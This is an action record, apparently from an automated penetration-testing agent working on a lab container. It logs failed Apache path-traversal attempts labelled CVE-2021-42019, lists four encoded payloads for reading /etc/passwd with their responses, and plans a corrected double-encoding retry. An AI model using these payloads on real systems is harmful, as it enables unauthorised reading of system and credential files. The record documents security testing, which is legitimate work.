# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## CVE-2021-42019 多前缀与编码变体文件读取测试结果\n\n四种 payload 变体全部返回非 200，CVE-2021-42019 文件读取通道在本配置下不可用：\n\n1. `/cgi-bin/.%252e/%252e%252e/%252e%252e/%252e%252e/etc/passwd` → 404 Not Found (196B)\n2. `/manual/.%252e/%252e%252e/%252e%252e/%252e%252e/etc/passwd` → 未执行（被其他节点覆盖）\n3. `/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd` → 403 Forbidden (199B)，但工具将 `%%` 转为了 `%25` 导致实际请求为 `/icons/.%25%2532%2565/...`\n4. `/icons/.%c0%ae/.%c0%ae/.%c0%ae/.%c0%ae/etc/passwd` → 404 Not Found (196B)\n\n### 关键分析\n- 第3个 payload 的 `%%32%65` 被工具在 packet mode 中二次编码为 `%25%2532%2565`，实际发送的不是预期的双重百分号编码，而是三重编码，导致 403。\n- 第1、2个 payload（`.%252e`）返回 404 表明 Apache 确实解码了路径（未拒绝），但最终解析的文件路径不存在。这说明 `.%252e` 被解码为 `.%2e`，但第二次解码（文件系统层）未将 `%2e` 还原为 `.`，或者 `mod_alias` 对 `/cgi-bin/` 和 `/manual/` 的 Alias 配置不允许穿越。\n- CVE-2021-42019 的核心是利用 Apache 2.4.50 的 `mod_alias` 双重解码 bug，需要目标 `httpd.conf` 中对应路径有 `Require all granted` 且启用了 `mod_cgi`。本容器可能缺少这些模块/配置。","identifier":"evidence_multi_prefix_fail","next_movements":[{"content":"第3个payload被工具二次编码，需用send_http_request_packet或调整packet内容确保%%32%65原样发送","id":"try_correct_double_percent_encoding","op":"add"}]}
```

